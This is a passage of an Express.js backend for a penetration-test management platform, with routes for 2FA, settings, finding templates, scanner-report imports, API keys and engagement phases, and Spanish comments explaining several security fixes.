  res.json({ ok: true });
});

app.delete("/api/usuarios/:id/totp", auth(["admin"]), async (req, res) => {
  const target = await qRow("SELECT username FROM users WHERE id=?", [req.params.id]);
  await qRun("UPDATE users SET totp_secret=NULL, totp_enabled=0 WHERE id=?", [req.params.id]);
  auditLog(req.user.id, req.user.username, "reset_totp", "users", req.params.id, `2FA reseteado para ${target?.username}`, req.ip);
  res.json({ ok: true });
});

app.put("/api/usuarios/:id/toggle", auth(["admin"]), async (req, res) => {
  const u = await qRow("SELECT id,is_active FROM users WHERE id=?", [req.params.id]);
  if (!u) return res.status(404).json({ error: "No encontrado" });
  if (req.params.id === req.user.id) return res.status(400).json({ error: "No podés desactivarte a vos mismo" });
  const newActive = u.is_active ? 0 : 1;
  await qRun("UPDATE users SET is_active=?, token_version=token_version+1 WHERE id=?", [newActive, req.params.id]);
  const toggled = await qRow("SELECT username FROM users WHERE id=?", [req.params.id]);
  auditLog(req.user.id, req.user.username, "toggle_user", "users", req.params.id,
    `Usuario ${toggled?.username} ${newActive ? 'habilitado' : 'bloqueado'}`, req.ip);
  res.json({ ok: true });
});

// ── TOTP personal (perfil) ────────────────────────────────────────────────────
// 🔴 U-10: el alta del 2FA pedía solo la sesión: con un token robado se ataba la cuenta a un
// autenticador ajeno. Ahora exige la contraseña antes de generar y mostrar el secreto.
app.post("/api/auth/totp/setup", auth(), async (req, res) => {
  const { password } = req.body || {};
  if (typeof password !== "string" || !password) return res.status(400).json({ error: "Contraseña requerida para activar 2FA" });
  const user = await qRow("SELECT id,username,email,totp_enabled,password_hash FROM users WHERE id=?", [req.user.id]);
  if (!user || !await bcrypt.compare(password, user.password_hash)) return res.status(400).json({ error: "Contraseña incorrecta" });
  if (user.totp_enabled) return res.status(400).json({ error: "2FA ya está activo" });
  const secret = generateTotpSecret();
  // Guardar secreto provisionalmente (no habilitar aún - se habilita tras verificar)
  await qRun("UPDATE users SET totp_secret=? WHERE id=?", [secret, req.user.id]);
  // ⚠️ El nombre de cuenta se escapa dentro de `uriDeAlta`. Armarlo a mano y volver a
  // codificarlo rompe el QR para cualquier usuario con ':' o '&' en el nombre.
  const uri = totpCanonico.uriDeAlta(secret, user.username, "Gungnir");
  res.json({ secret, uri });
});

app.post("/api/auth/totp/verify", auth(), async (req, res) => {
  const { code } = req.body;
  const user = await qRow("SELECT id,totp_secret,totp_enabled FROM users WHERE id=?", [req.user.id]);
  if (!user.totp_secret) return res.status(400).json({ error: "Primero iniciá el setup de 2FA" });
  if (!verifyTotp(user.totp_secret, String(code))) return res.status(400).json({ error: "Código incorrecto" });
  await qRun("UPDATE users SET totp_enabled=1 WHERE id=?", [req.user.id]);
  auditLog(req.user.id, req.user.username, "totp_enabled", "users", req.user.id, "2FA activado", req.ip);
  res.json({ ok: true });
});

// 🔴 Desactivar el 2FA exige la contraseña y un código vigente. Antes la contraseña era
// opcional: con una sesión robada alcanzaba un DELETE con el cuerpo vacío.
app.delete("/api/auth/totp", auth(), async (req, res) => {
  const { password, code } = req.body || {};
  if (!password || typeof password !== "string" || !code)
    return res.status(400).json({ error: "Contraseña y código 2FA requeridos" });
  const user = await qRow("SELECT * FROM users WHERE id=?", [req.user.id]);
  if (!user || !await bcrypt.compare(password, user.password_hash)) {
    return res.status(400).json({ error: "Contraseña incorrecta" });
  }
  if (user.totp_secret && !verifyTotp(user.totp_secret, String(code))) {
    return res.status(400).json({ error: "Código incorrecto" });
  }
  await qRun("UPDATE users SET totp_secret=NULL, totp_enabled=0, token_version=token_version+1 WHERE id=?", [req.user.id]);
  auditLog(req.user.id, req.user.username, "totp_disabled", "users", req.user.id, "2FA desactivado", req.ip);
  res.json({ ok: true });
});

// ── PERFIL ────────────────────────────────────────────────────────────────────
app.get("/api/perfil", auth(), async (req, res) => {
  const user = await qRow(
    "SELECT id,username,email,full_name,role,totp_enabled,last_login,created_at FROM users WHERE id=?",
    [req.user.id]
  );
  res.json(user);
});

app.put("/api/perfil", auth(), async (req, res) => {
  const { full_name, email } = req.body;
  await qRun("UPDATE users SET full_name=?, email=? WHERE id=?", [full_name, email, req.user.id]);
  res.json(await qRow("SELECT id,username,email,full_name,role FROM users WHERE id=?", [req.user.id]));
});

// ── AUDITORÍA ─────────────────────────────────────────────────────────────────
app.get("/api/auditoria", auth(["admin","auditor"]), async (req, res) => {
  const limit  = Math.min(parseInt(req.query.limit) || 100, 500);
  const offset = parseInt(req.query.offset) || 0;
  const rows = await qRows(
    "SELECT id,user_id,username,action,entity,entity_id,detail,ip,created_at FROM audit_logs ORDER BY created_at DESC LIMIT ? OFFSET ?",
    [limit, offset]
  );
  const total = await qRow("SELECT COUNT(*) AS c FROM audit_logs");
  res.json({ rows, total: total.c });
});

// ── SETTINGS ─────────────────────────────────────────────────────────────────
// 🔴 Solo las claves del informe (report_*): la tabla settings guarda también las API keys de
// Shodan, VirusTotal y Censys (recon_key_*), y esta ruta las devolvía completas a cualquier
// rol, incluido el lector. Las claves de recon tienen su ruta propia, solo admin y enmascaradas.
const SETTINGS_PUBLICOS = ["report_org_name", "report_org_email", "report_org_website", "report_disclaimer"];
async function settingsPublicos() {
  const rows = await qRows("SELECT `key`, `value` FROM settings");
  const obj = {};
  for (const r of rows) if (SETTINGS_PUBLICOS.includes(r.key)) obj[r.key] = r.value;
  return obj;
}

app.get("/api/settings", auth(), async (req, res) => {
  res.json(await settingsPublicos());
});

app.put("/api/settings", auth(["admin"]), async (req, res) => {
  for (const [k, v] of Object.entries(req.body || {})) {
    if (!SETTINGS_PUBLICOS.includes(k)) continue;
    await qRun("INSERT INTO settings (`key`,`value`) VALUES (?,?) ON DUPLICATE KEY UPDATE `value`=?", [k, v, v]);
  }
  auditLog(req.user.id, req.user.username, "update_settings", "settings", null, null, req.ip);
  res.json(await settingsPublicos());
});

// ── FINDING TEMPLATES ─────────────────────────────────────────────────────────
app.get("/api/templates/findings", auth(), async (req, res) => {
  const { q, category, severity } = req.query;
  let sql = "SELECT id,title,category,severity,cwe_id,cwe_name,owasp_category,cvss_vector_31,cvss_score_31,is_builtin,created_by,created_at FROM finding_templates WHERE 1=1";
  const params = [];
  if (q) { sql += " AND (title LIKE ? OR category LIKE ? OR cwe_name LIKE ?)"; const p = `%${q}%`; params.push(p,p,p); }
  if (category) { sql += " AND category=?"; params.push(category); }
  if (severity)  { sql += " AND severity=?";  params.push(severity); }
  sql += " ORDER BY is_builtin DESC, title";
  res.json(await qRows(sql, params));
});

app.get("/api/templates/findings/:id", auth(), async (req, res) => {
  const t = await qRow("SELECT * FROM finding_templates WHERE id=?", [req.params.id]);
  if (!t) return res.status(404).json({ error: "No encontrado" });
  res.json(t);
});

app.post("/api/templates/findings", auth(["admin","auditor","pentester"]), async (req, res) => {
  const { title, category, severity, description, steps_to_reproduce, recommendation,
          cwe_id, cwe_name, owasp_category, cvss_vector_31, cvss_score_31, references_list } = req.body;
  if (!title) return res.status(400).json({ error: "title es requerido" });
  const id = uuidv4();
  await qRun(
    `INSERT INTO finding_templates (id,title,category,severity,description,steps_to_reproduce,recommendation,cwe_id,cwe_name,owasp_category,cvss_vector_31,cvss_score_31,references_list,is_builtin,created_by)
     VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,0,?)`,
    [id, title, category||null, severity||'medium', description||null, steps_to_reproduce||null, recommendation||null,
     cwe_id||null, cwe_name||null, owasp_category||null, cvss_vector_31||null, cvss_score_31||null,
     references_list?JSON.stringify(references_list):null, req.user.id]
  );
  res.status(201).json(await qRow("SELECT * FROM finding_templates WHERE id=?", [id]));
});

app.put("/api/templates/findings/:id", auth(["admin","auditor","pentester"]), async (req, res) => {
  const t = await qRow("SELECT id,is_builtin,created_by FROM finding_templates WHERE id=?", [req.params.id]);
  if (!t) return res.status(404).json({ error: "No encontrado" });
  if (t.is_builtin && req.user.role !== 'admin') return res.status(403).json({ error: "No podés editar templates built-in" });
  const { title, category, severity, description, steps_to_reproduce, recommendation,
          cwe_id, cwe_name, owasp_category, cvss_vector_31, cvss_score_31, references_list } = req.body;
  await qRun(
    `UPDATE finding_templates SET title=?,category=?,severity=?,description=?,steps_to_reproduce=?,recommendation=?,
     cwe_id=?,cwe_name=?,owasp_category=?,cvss_vector_31=?,cvss_score_31=?,references_list=? WHERE id=?`,
    [title, category||null, severity||'medium', description||null, steps_to_reproduce||null, recommendation||null,
     cwe_id||null, cwe_name||null, owasp_category||null, cvss_vector_31||null, cvss_score_31||null,
     references_list?JSON.stringify(references_list):null, req.params.id]
  );
  res.json(await qRow("SELECT * FROM finding_templates WHERE id=?", [req.params.id]));
});

app.delete("/api/templates/findings/:id", auth(["admin","auditor"]), async (req, res) => {
  const t = await qRow("SELECT id,is_builtin FROM finding_templates WHERE id=?", [req.params.id]);
  if (!t) return res.status(404).json({ error: "No encontrado" });
  if (t.is_builtin && req.user.role !== 'admin') return res.status(403).json({ error: "No podés eliminar templates built-in" });
  await qRun("DELETE FROM finding_templates WHERE id=?", [req.params.id]);
  res.json({ ok: true });
});

// ── SCANNER IMPORT ────────────────────────────────────────────────────────────
const scannerUpload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 50 * 1024 * 1024 } });

// 🔴 U-09: las regex `<tag…>([\s\S]*?)</tag>` son cuadráticas cuando hay muchas aperturas sin
// cierre (cada una recorre hasta el final), y la subida admite 50 MB. Estas búsquedas son
// lineales y dan el mismo resultado: si la primera apertura no tiene cierre, ninguna lo tiene.
function xmlBloque(xml, tag, desde = 0) {
  const abre = new RegExp(`<${tag}(?=[\\s>])`, 'gi');
  abre.lastIndex = desde;
  const a = abre.exec(xml);
  if (!a) return null;
  const finAbre = xml.indexOf('>', a.index);
  if (finAbre < 0) return null;
  const cierra = new RegExp(`</${tag}>`, 'gi');
  cierra.lastIndex = finAbre + 1;
  const c = cierra.exec(xml);
  if (!c) return null;
  return { inicio: a.index, attrs: xml.slice(a.index + a[0].length, finAbre), cuerpo: xml.slice(finAbre + 1, c.index), fin: c.index + c[0].length };
}
function xmlGetTag(xml, tag) {
  const b = xmlBloque(xml, tag);
  return b ? b.cuerpo.replace(/<!\[CDATA\[|\]\]>/g, '').replace(/<[^>]+>/g, ' ').replace(/\s+/g,' ').trim() : '';
}
function xmlGetAttr(xml, tag, attr) {
  // Anclada al principio: sin el ^, cada "<tag" dentro de los atributos era otro punto de partida.
  const re = new RegExp(`^<${tag}[^>]*\\s${attr}="([^"]*)"`, 'i');
  const m = re.exec(xml); return m ? m[1] : '';
}
function nessusToSeverity(s) { return {4:'critical',3:'high',2:'medium',1:'low',0:'info'}[s]||'medium'; }
function burpToSeverity(s) {
  const m = {high:'high',medium:'medium',low:'low',information:'info',informational:'info',critical:'critical'};
  return m[(s||'').toLowerCase()]||'medium';
}
function openvasToSeverity(score) {
  const n = parseFloat(score)||0;
  if (n>=9) return 'critical'; if(n>=7) return 'high'; if(n>=4) return 'medium'; if(n>0) return 'low'; return 'info';
}

function parseNessus(xml) {
  const findings = [];
  // Inicio de cada ReportHost, en una sola pasada: antes se buscaba desde el principio del
  // archivo para cada hallazgo (cuadrático) y además siempre daba el primer host.
  const hosts = [];
  for (const hm of xml.matchAll(/<ReportHost name="([^"]*)"/g)) hosts.push({ pos: hm.index, name: hm[1] });
  let h = -1;
  for (let b = xmlBloque(xml, 'ReportItem'); b; b = xmlBloque(xml, 'ReportItem', b.fin)) {
    const attrs = b.attrs; const body = b.cuerpo;
    while (h + 1 < hosts.length && hosts[h + 1].pos < b.inicio) h++;
    const pluginName = xmlGetAttr(`<x ${attrs}/>`, 'x', 'pluginName')||xmlGetTag(body,'pluginName');
    const port       = xmlGetAttr(`<x ${attrs}/>`, 'x', 'port');
    const protocol   = xmlGetAttr(`<x ${attrs}/>`, 'x', 'protocol');
    const severityN  = xmlGetAttr(`<x ${attrs}/>`, 'x', 'severity');
    const svcName    = xmlGetAttr(`<x ${attrs}/>`, 'x', 'svc_name');
    const host       = h >= 0 ? hosts[h].name : '';
    if (!pluginName || pluginName==='Nessus SYN scanner' || pluginName==='Nessus TCP scanner') continue;
    findings.push({
      title: pluginName,
      severity: nessusToSeverity(parseInt(severityN)||0),
      affected_asset: [host,svcName,port,protocol].filter(Boolean).join(' '),
      description: xmlGetTag(body,'description'),
      steps_to_reproduce: xmlGetTag(body,'plugin_output'),
      recommendation: xmlGetTag(body,'solution'),
      cvss_vector_31: xmlGetTag(body,'cvss3_vector'),
      cvss_score_31: parseFloat(xmlGetTag(body,'cvss3_base_score'))||null,
      cwe_id: xmlGetTag(body,'cwe'),
      owasp_category: '',
    });
  }
  return findings;
}

function parseBurp(xml) {
  const findings = [];
  const re = /<issue>([\s\S]*?)<\/issue>/gi;
  let m;
  while ((m = re.exec(xml)) !== null) {
    const body = m[1];
    const host = xmlGetTag(body,'host');
    const path = xmlGetTag(body,'path');
    findings.push({
      title: xmlGetTag(body,'name'),
      severity: burpToSeverity(xmlGetTag(body,'severity')),
      affected_asset: host + (path||''),
      description: xmlGetTag(body,'issueBackground') || xmlGetTag(body,'issueDetail'),
      steps_to_reproduce: '',
      recommendation: xmlGetTag(body,'remediationBackground') || xmlGetTag(body,'remediationDetail'),
      cvss_vector_31: null,
      cvss_score_31: null,
      cwe_id: '',
      owasp_category: '',
    });
  }
  return findings;
}

function parseOpenVAS(xml) {
  const findings = [];
  const re = /<result\s[^>]*>([\s\S]*?)<\/result>/gi;
  let m;
  while ((m = re.exec(xml)) !== null) {
    const body = m[1];
    const score = xmlGetTag(body,'severity') || xmlGetTag(body,'cvss_base');
    if (parseFloat(score) === 0) continue; // skip informational
    findings.push({
      title: xmlGetTag(body,'name') || xmlGetTag(xmlGetTag(body,'nvt'),'name'),
      severity: openvasToSeverity(score),
      affected_asset: [xmlGetTag(body,'host'),xmlGetTag(body,'port')].filter(Boolean).join(':'),
      description: xmlGetTag(body,'description'),
      steps_to_reproduce: '',
      recommendation: xmlGetTag(body,'solution') || xmlGetTag(body,'tags'),
      cvss_vector_31: null,
      cvss_score_31: parseFloat(score)||null,
      cwe_id: '',
      owasp_category: '',
    });
  }
  return findings;
}

function parseNmap(xml) {
  const findings = [];
  // Ports that warrant elevated severity
  const RISKY_PORTS = {
    21: 'low', 23: 'high', 25: 'low', 53: 'low',
    111: 'low', 135: 'medium', 137: 'low', 139: 'medium',
    445: 'medium', 512: 'high', 513: 'high', 514: 'high',
    1433: 'medium', 1521: 'medium', 3306: 'medium',
    3389: 'medium', 5900: 'medium', 6379: 'medium',
    27017: 'medium', 5432: 'medium',
  };
  const hostRe = /<host[\s>]([\s\S]*?)<\/host>/gi;
  let hm;
  while ((hm = hostRe.exec(xml)) !== null) {
    const hostBody = hm[1];
    // Extract IP/hostname
    const addrMatch = /address[^>]*addr="([^"]+)"[^>]*addrtype="ipv4"/.exec(hostBody)
      || /address[^>]*addrtype="ipv4"[^>]*addr="([^"]+)"/.exec(hostBody);
    const ip = addrMatch ? addrMatch[1] : '';
    const hostnameMatch = /<hostname[^>]*name="([^"]+)"/.exec(hostBody);
    const hostname = hostnameMatch ? hostnameMatch[1] : '';
    const host = hostname || ip;
    // Check host is up
    const stateMatch = /<status[^>]*state="([^"]+)"/.exec(hostBody);
    if (stateMatch && stateMatch[1] !== 'up') continue;
    // Parse open ports
    const portRe = /<port\s+protocol="([^"]+)"\s+portid="([^"]+)">([\s\S]*?)<\/port>/gi;
    let pm;
    while ((pm = portRe.exec(hostBody)) !== null) {
      const proto = pm[1]; const portId = parseInt(pm[2]); const portBody = pm[3];
      // Only open ports
      const portState = /<state\s+state="([^"]+)"/.exec(portBody);
      if (!portState || portState[1] !== 'open') continue;
      // Service info
      const svcMatch = /<service([^>]*)>/.exec(portBody);
      const svcName    = svcMatch ? (xmlGetAttr(svcMatch[0],'service','name')||'') : '';
      const svcProduct = svcMatch ? (xmlGetAttr(svcMatch[0],'service','product')||'') : '';
      const svcVersion = svcMatch ? (xmlGetAttr(svcMatch[0],'service','version')||'') : '';
      const extraInfo  = svcMatch ? (xmlGetAttr(svcMatch[0],'service','extrainfo')||'') : '';
      const svcLabel = [svcName.toUpperCase(), svcProduct, svcVersion].filter(Boolean).join(' ');
      const title = `Open Port ${portId}/${proto}${svcLabel ? ' - ' + svcLabel : ''}`;
      const descParts = [];
      if (svcProduct || svcVersion) descParts.push(`Service: ${[svcProduct,svcVersion].filter(Boolean).join(' ')}`);
      if (extraInfo) descParts.push(`Details: ${extraInfo}`);
      if (hostname && ip && hostname !== ip) descParts.push(`Host: ${hostname} (${ip})`);
      else if (host) descParts.push(`Host: ${host}`);
      const severity = RISKY_PORTS[portId] || 'info';
      findings.push({
        title,
        severity,
        affected_asset: `${host}:${portId}/${proto}`,
        description: descParts.join('\n'),
        steps_to_reproduce: `nmap -sV -p ${portId} ${ip || host}`,
        recommendation: 'Verify that this service is intentionally exposed. Ensure firewall rules restrict access to authorized sources only. Review the service version for known vulnerabilities.',
        cvss_vector_31: null,
        cvss_score_31: null,
        cwe_id: '',
        owasp_category: '',
      });
    }
  }
  return findings;
}

app.post("/api/engagements/:id/import-scan", auth(["admin","auditor","pentester"]), scannerUpload.single("file"), async (req, res) => {
  const eng = await qRow("SELECT id FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "Engagement no encontrado" });
  if (!req.file) return res.status(400).json({ error: "Archivo requerido" });

  const { scanner_type, phase_type } = req.body;
  const xml = req.file.buffer.toString('utf8');
  let findings = [];

  try {
    if (scanner_type === 'nessus')       findings = parseNessus(xml);
    else if (scanner_type === 'burp')    findings = parseBurp(xml);
    else if (scanner_type === 'openvas') findings = parseOpenVAS(xml);
    else if (scanner_type === 'nmap')    findings = parseNmap(xml);
    else return res.status(400).json({ error: "scanner_type debe ser nessus, burp, openvas o nmap" });
  } catch(e) {
    return res.status(400).json({ error: "Error al parsear el archivo: " + e.message });
  }

  if (!findings.length) return res.status(400).json({ error: "No se encontraron hallazgos en el archivo" });

  const created = [];
  for (const f of findings) {
    if (!f.title) continue;
    const fid = uuidv4();
    await qRun(
      `INSERT INTO findings (id,engagement_id,phase_type,title,description,steps_to_reproduce,affected_asset,cvss_vector_31,cvss_score_31,severity,cwe_id,owasp_category,recommendation,status,created_by)
       VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
      [fid, req.params.id, phase_type||'scanning', f.title, f.description||null, f.steps_to_reproduce||null,
       f.affected_asset||null, f.cvss_vector_31||null, f.cvss_score_31||null,
       f.severity||'medium', f.cwe_id||null, f.owasp_category||null, f.recommendation||null,
       'open', req.user.id]
    );
    created.push({ id: fid, title: f.title, severity: f.severity });
  }

  auditLog(req.user.id, req.user.username, "import_scan", "findings", req.params.id,
    `Import ${scanner_type}: ${created.length} hallazgos importados`, req.ip);
  res.json({ imported: created.length, findings: created });
});

// ── INVENTARIO Y VULNERABILIDADES ─────────────────────────────────────────────
// Inventario único de activos (módulo canónico de utiles/activos, copiado en inventario/): vive en
// inventario-community.js. Los activos son de cada cliente; al unir dos, sus vulnerabilidades pasan
// al que queda.
inventarioCommunity.montar(app, { auth, auditLog, qRow, qRows, qRun, alFusionar: vulnerabilidades.alFusionar({ qRow, qRows, qRun }) });

// Vulnerabilidades: seguimiento continuo por cliente (importación manual de escaneos, deduplicación,
// cierre y reapertura), con prioridad por EPSS y KEV (descarga diaria) y plazos por severidad. Vive en
// vulnerabilidades.js. Los conectores programados y la API para CI/CD son de Gungnir Pro.
const vulnerabilidadesApi = vulnerabilidades.montar(app, { auth, auditLog, qRow, qRows, qRun, transaccion });

// Asistente de IA (Forseti). Edición Community: SOLO IA LOCAL (Ollama o un servidor compatible de la red); sin clave
// en el .env el botón no aparece, y un proveedor que mandaría los datos afuera queda rechazado. Actúa con la sesión
// de quien lo usa y nunca administra. Módulo común de utiles/asistente; lo propio de Community en
// asistente-gungnir-community.js.
const asistente = require("./asistente-gungnir-community").montar(app, { PORT, auth: auth(), qRow, qRows, qRun, auditLog });

// ── API KEYS ──────────────────────────────────────────────────────────────────
const crypto = require("crypto");

app.get("/api/api-keys", auth(), async (req, res) => {
  const keys = await qRows(
    "SELECT id,name,key_prefix,permissions,last_used,expires_at,is_active,created_at FROM api_keys WHERE user_id=? ORDER BY created_at DESC",
    [req.user.id]
  );
  res.json(keys);
});

app.post("/api/api-keys", auth(), async (req, res) => {
  const { name, expires_in_days, permissions } = req.body;
  if (!name) return res.status(400).json({ error: "name es requerido" });

  const rawKey = "gngr_" + crypto.randomBytes(32).toString("hex");
  const hash   = await bcrypt.hash(rawKey, 10);
  const prefix = rawKey.slice(0, 12);
  const id     = uuidv4();

  let expires_at = null;
  if (expires_in_days && parseInt(expires_in_days) > 0) {
    expires_at = new Date(Date.now() + parseInt(expires_in_days) * 86400000)
      .toISOString().slice(0,19).replace("T"," ");
  }

  await qRun(
    "INSERT INTO api_keys (id,name,key_hash,key_prefix,user_id,permissions,expires_at) VALUES (?,?,?,?,?,?,?)",
    [id, name, hash, prefix, req.user.id, permissions?JSON.stringify(permissions):null, expires_at]
  );
  // Only returned once
  res.status(201).json({ id, name, key_prefix: prefix, raw_key: rawKey, expires_at, created_at: new Date().toISOString() });
});

app.delete("/api/api-keys/:id", auth(), async (req, res) => {
  const k = await qRow("SELECT id,user_id FROM api_keys WHERE id=?", [req.params.id]);
  if (!k) return res.status(404).json({ error: "No encontrado" });
  // Solo admin o el owner pueden revocar
  if (k.user_id !== req.user.id && req.user.role !== 'admin') return res.status(403).json({ error: "Sin permiso" });
  await qRun("DELETE FROM api_keys WHERE id=?", [req.params.id]);
  res.json({ ok: true });
});

// Admin puede ver todas las API keys
app.get("/api/api-keys/all", auth(["admin"]), async (req, res) => {
  const keys = await qRows(
    `SELECT ak.id,ak.name,ak.key_prefix,ak.permissions,ak.last_used,ak.expires_at,ak.is_active,ak.created_at,
            u.username,u.full_name
     FROM api_keys ak JOIN users u ON u.id=ak.user_id ORDER BY ak.created_at DESC`
  );
  res.json(keys);
});

// ── Custom Phases ─────────────────────────────────────────────────────────────
const docUpload = multer({ dest: UPLOADS_DIR, limits: { fileSize: 100 * 1024 * 1024 } });

// List phases
app.get("/api/engagements/:id/custom-phases", auth(), async (req, res) => {
  const eng = await qRow("SELECT id,mode FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "No encontrado" });
  const phases = await qRows(
    "SELECT cp.*, u.full_name AS author_name, " +
    "(SELECT COUNT(*) FROM custom_phase_docs d WHERE d.phase_id=cp.id) AS docs_count, " +
    "(SELECT COUNT(*) FROM custom_phase_updates u2 WHERE u2.phase_id=cp.id) AS updates_count " +
    "FROM custom_phases cp LEFT JOIN users u ON u.id=cp.created_by " +
    "WHERE cp.engagement_id=? ORDER BY cp.order_index ASC, cp.created_at ASC",
    [req.params.id]
  );
  res.json(phases);
});

// Create phase
app.post("/api/engagements/:id/custom-phases", auth(["admin","auditor","pentester"]), async (req, res) => {
  const eng = await qRow("SELECT id FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "No encontrado" });
  const { name, description, order_index } = req.body;
  if (!name?.trim()) return res.status(400).json({ error: "El nombre de la fase es requerido" });
  const maxOrder = await qRow("SELECT MAX(order_index) AS m FROM custom_phases WHERE engagement_id=?", [req.params.id]);
  const idx = order_index != null ? order_index : ((maxOrder?.m ?? -1) + 1);
  const id = uuidv4();
  await qRun(
    "INSERT INTO custom_phases (id,engagement_id,name,description,order_index,created_by) VALUES (?,?,?,?,?,?)",
    [id, req.params.id, name.trim(), description||null, idx, req.user.id]
  );
  res.status(201).json(await qRow("SELECT * FROM custom_phases WHERE id=?", [id]));
});

// Update phase
app.put("/api/engagements/:id/custom-phases/:phaseId", auth(["admin","auditor","pentester"]), async (req, res) => {
  const phase = await qRow("SELECT id FROM custom_phases WHERE id=? AND engagement_id=?", [req.params.phaseId, req.params.id]);
  if (!phase) return res.status(404).json({ error: "Fase no encontrada" });
  const { name, description, work_plan, status, order_index } = req.body;
  await qRun(
    "UPDATE custom_phases SET name=COALESCE(?,name), description=COALESCE(?,description), work_plan=COALESCE(?,work_plan), status=COALESCE(?,status), order_index=COALESCE(?,order_index) WHERE id=?",
    [name||null, description||null, work_plan!==undefined?work_plan:null, status||null, order_index!=null?order_index:null, req.params.phaseId]
  );
  res.json(await qRow("SELECT * FROM custom_phases WHERE id=?", [req.params.phaseId]));
});

// Delete phase
app.delete("/api/engagements/:id/custom-phases/:phaseId", auth(["admin","auditor"]), async (req, res) => {
  const phase = await qRow("SELECT id FROM custom_phases WHERE id=? AND engagement_id=?", [req.params.phaseId, req.params.id]);
  if (!phase) return res.status(404).json({ error: "Fase no encontrada" });
  // Delete docs files from disk
  const docs = await qRows("SELECT filename FROM custom_phase_docs WHERE phase_id=?", [req.params.phaseId]);
  for (const d of docs) {
    try { fs.unlinkSync(path.join(UPLOADS_DIR, d.filename)); } catch {}
  }
  await qRun("DELETE FROM custom_phases WHERE id=?", [req.params.phaseId]);
  res.json({ ok: true });
});

// ── Custom Phase Documents ────────────────────────────────────────────────────
app.get("/api/engagements/:id/custom-phases/:phaseId/documents", auth(), async (req, res) => {
  const phase = await qRow("SELECT id FROM custom_phases WHERE id=? AND engagement_id=?", [req.params.phaseId, req.params.id]);
  if (!phase) return res.status(404).json({ error: "Fase no encontrada" });
  const docs = await qRows(
    "SELECT d.*, u.full_name AS uploader_name FROM custom_phase_docs d LEFT JOIN users u ON u.id=d.uploaded_by WHERE d.phase_id=? ORDER BY d.uploaded_at DESC",
    [req.params.phaseId]
  );
  res.json(docs);
});

app.post("/api/engagements/:id/custom-phases/:phaseId/documents", auth(["admin","auditor","pentester"]), docUpload.single("file"), async (req, res) => {
  const phase = await qRow("SELECT id FROM custom_phases WHERE id=? AND engagement_id=?", [req.params.phaseId, req.params.id]);
  if (!phase) return res.status(404).json({ error: "Fase no encontrada" });
  if (!req.file) return res.status(400).json({ error: "No se recibió archivo" });
  const did = uuidv4();
  await qRun(
    "INSERT INTO custom_phase_docs (id,phase_id,engagement_id,filename,original_name,file_type,file_size,caption,uploaded_by) VALUES (?,?,?,?,?,?,?,?,?)",
    [did, req.params.phaseId, req.params.id, req.file.filename, req.file.originalname, req.file.mimetype, req.file.size, req.body.caption||null, req.user.id]
  );
  res.status(201).json(await qRow("SELECT * FROM custom_phase_docs WHERE id=?", [did]));
});

app.get("/api/engagements/:id/custom-phases/:phaseId/documents/:docId/download", auth(), async (req, res) => {
  const doc = await qRow("SELECT * FROM custom_phase_docs WHERE id=? AND phase_id=?", [req.params.docId, req.params.phaseId]);
  if (!doc) return res.status(404).json({ error: "Documento no encontrado" });
  const filePath = path.join(UPLOADS_DIR, doc.filename);
  if (!fs.existsSync(filePath)) return res.status(404).json({ error: "Archivo no encontrado en disco" });
  res.download(filePath, doc.original_name);
});

app.delete("/api/engagements/:id/custom-phases/:phaseId/documents/:docId", auth(["admin","auditor","pentester"]), async (req, res) => {
  const doc = await qRow("SELECT * FROM custom_phase_docs WHERE id=? AND phase_id=?", [req.params.docId, req.params.phaseId]);
  if (!doc) return res.status(404).json({ error: "Documento no encontrado" });
  try { fs.unlinkSync(path.join(UPLOADS_DIR, doc.filename)); } catch {}
  await qRun("DELETE FROM custom_phase_docs WHERE id=?", [req.params.docId]);
  res.json({ ok: true });
});

// ── Custom Phase Updates (activity feed) ─────────────────────────────────────
app.get("/api/engagements/:id/custom-phases/:phaseId/updates", auth(), async (req, res) => {
  const phase = await qRow("SELECT id FROM custom_phases WHERE id=? AND engagement_id=?", [req.params.phaseId, req.params.id]);
  if (!phase) return res.status(404).json({ error: "Fase no encontrada" });
  const updates = await qRows(
    "SELECT u.*, usr.full_name AS author_name FROM custom_phase_updates u LEFT JOIN users usr ON usr.id=u.created_by WHERE u.phase_id=? ORDER BY u.created_at DESC",
    [req.params.phaseId]
  );
  // Adjuntar imágenes a cada actualización
  for (const upd of updates) {
    upd.images = await qRows(
      "SELECT * FROM custom_phase_update_images WHERE update_id=? ORDER BY uploaded_at",
      [upd.id]
    );
  }
  res.json(updates);
});

app.post("/api/engagements/:id/custom-phases/:phaseId/updates", auth(["admin","auditor","pentester"]), async (req, res) => {
  const phase = await qRow("SELECT id FROM custom_phases WHERE id=? AND engagement_id=?", [req.params.phaseId, req.params.id]);
  if (!phase) return res.status(404).json({ error: "Fase no encontrada" });
  const { content } = req.body;
  if (!content?.trim()) return res.status(400).json({ error: "El contenido no puede estar vacío" });
  const uid = uuidv4();
  await qRun(
    "INSERT INTO custom_phase_updates (id,phase_id,content,created_by) VALUES (?,?,?,?)",
    [uid, req.params.phaseId, content.trim(), req.user.id]
  );
  res.status(201).json(await qRow(
    "SELECT u.*, usr.full_name AS author_name FROM custom_phase_updates u LEFT JOIN users usr ON usr.id=u.created_by WHERE u.id=?",
    [uid]
  ));
});

app.delete("/api/engagements/:id/custom-phases/:phaseId/updates/:updateId", auth(["admin","auditor"]), async (req, res) => {
  // Borrar imágenes asociadas primero
  const imgs = await qRows("SELECT filename FROM custom_phase_update_images WHERE update_id=?", [req.params.updateId]);
  for (const img of imgs) {
    const fp = path.join(UPLOADS_DIR, img.filename);
    if (fs.existsSync(fp)) fs.unlinkSync(fp);
  }
  await qRun("DELETE FROM custom_phase_updates WHERE id=? AND phase_id=?", [req.params.updateId, req.params.phaseId]);
  res.json({ ok: true });
});

// ── Imágenes de actualizaciones ───────────────────────────────────────────────
app.post("/api/engagements/:id/custom-phases/:phaseId/updates/:updateId/images",
  auth(["admin","auditor","pentester"]), docUpload.single("file"), async (req, res) => {
  const update = await qRow(
    "SELECT u.id FROM custom_phase_updates u WHERE u.id=? AND u.phase_id=?",
    [req.params.updateId, req.params.phaseId]
  );
  if (!update) return res.status(404).json({ error: "Actualización no encontrada" });
